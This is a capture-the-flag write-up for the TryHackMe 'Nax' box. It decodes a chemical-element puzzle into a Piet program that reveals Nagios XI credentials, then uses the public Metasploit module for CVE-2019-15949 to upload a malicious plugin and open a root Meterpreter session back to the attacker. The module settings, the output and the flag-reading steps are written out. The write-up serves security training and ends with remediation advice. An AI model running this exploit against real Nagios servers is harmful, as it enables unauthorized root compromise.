# Nax — TryHackMe (Medium)

**Techniques:** Steganography puzzle (chemical elements → Piet esoteric
language), Nagios XI authenticated RCE (CVE-2019-15949), public Metasploit
module

## Overview

A puzzle-heavy box more than a classic web chain. A sequence of chemical
element symbols decodes into ASCII and points to an image, which turns out
to be a program written in Piet, an esoteric language where pixel colors
are the code. Running it through its interpreter reveals Nagios XI
credentials. Nagios XI 5.5.6 is then vulnerable to an authenticated RCE
with a ready-made Metasploit module, which goes straight to root.

## Recon

```bash
nmap -sC -sV -Pn 10.112.157.164
```

```
22/tcp  ssh   OpenSSH 7.2p2
25/tcp  smtp  Postfix
80/tcp  http  Apache 2.4.18
389/tcp ldap  OpenLDAP
443/tcp https Apache 2.4.18 — cert org: "Nagios Enterprises"
```

The TLS certificate's organization name is the first real clue: this box
is running Nagios XI, even before anything is confirmed on the web app
itself.

## The Puzzle: Chemical Elements → Piet Program

Somewhere on the site (page source/comment) is a sequence of chemical
element symbols:

```
Ag - Hg - Ta - Sb - Po - Pd - Hg - Pt - Lr
```

Converting each symbol to its atomic number gives a string of numbers:

```
47 80 73 51 84 46 80 78 103
```

Treating those as ASCII codes decodes to a filename:

![Decoding the element sequence](images/decode-elements.png)

```
PI3T.PNG
```

![Finding the PI3T.png file](images/pi3t-file.png)

The image itself is written in Piet, an esoteric programming language
where program logic is encoded as blocks of color rather than text.
Running it requires its own interpreter:

```bash
wget http://www.bertnase.de/npiet/npiet-1.3f.tar.gz
tar -xzf npiet-1.3f.tar.gz
cd npiet-1.3f
./configure
make
```

The build fails on a modern system due to an outdated function signature.
Fixing it:

```c
// npiet.c, around line 2772
// before:
do_signal ()
// after:
do_signal (int sig)
```

The interpreter also needs a `.ppm` input rather than `.png`:

```bash
sudo apt install imagemagick
convert PI3T.png PI3T.ppm
./npiet PI3T.ppm
```

Running the Piet program outputs a password:

```
nagiosadmin:[REDACTED]
```

![Output of running the Piet program](images/npiet-output.png)

## Logging into Nagios XI

With the recovered credentials, the Nagios XI admin panel at
`https://10.112.157.164` becomes accessible:

![Nagios XI login](images/nagios-login.png)

![Nagios XI dashboard](images/nagios-dashboard.png)

The version shown is 5.5.6, which matches a known authenticated RCE:

![Version confirmed vulnerable](images/nagios-version.png)

```
CVE-2019-15949
```

## Exploitation: Metasploit

```
exploit/linux/http/nagios_xi_plugins_check_plugin_authenticated_rce
```

```
set RHOSTS 10.112.157.164
set PASSWORD [REDACTED]
set LHOST <attacker-ip>
run
```

```
[+] Successfully authenticated to Nagios XI.
[*] Target is Nagios XI with version 5.5.6.
[+] The target appears to be vulnerable.
[*] Uploading malicious 'check_ping' plugin...
[+] Successfully uploaded plugin.
[*] Meterpreter session 1 opened
```

**Why this works:** Nagios XI lets authenticated users manage monitoring
plugins, including uploading new ones. The exploit abuses this to drop a
malicious "plugin" that's actually attacker-controlled code, then triggers
its execution through the normal plugin-check flow, no separate
vulnerability needed beyond valid credentials and that trust.

## User Flag

```bash
meterpreter > search -f user.txt
meterpreter > cat /home/galand/user.txt
```

```
THM{[REDACTED]}
```

## Root

The exploited service was already running as root, so the Meterpreter
session is already fully privileged, no separate privesc step needed:

```bash
meterpreter > shell
whoami
# root
cat /root/root.txt
```

```
THM{[REDACTED]}
```

## Fix It

- Don't hide credentials behind "clever" puzzles as a substitute for
  actual secret management, this is a CTF trope, not a real control.
- Keep Nagios XI patched. CVE-2019-15949 is a well-known authenticated
  RCE with a public Metasploit module.
- Nagios XI running as root is a single point of failure, run monitoring
  services with the least privilege they actually need.
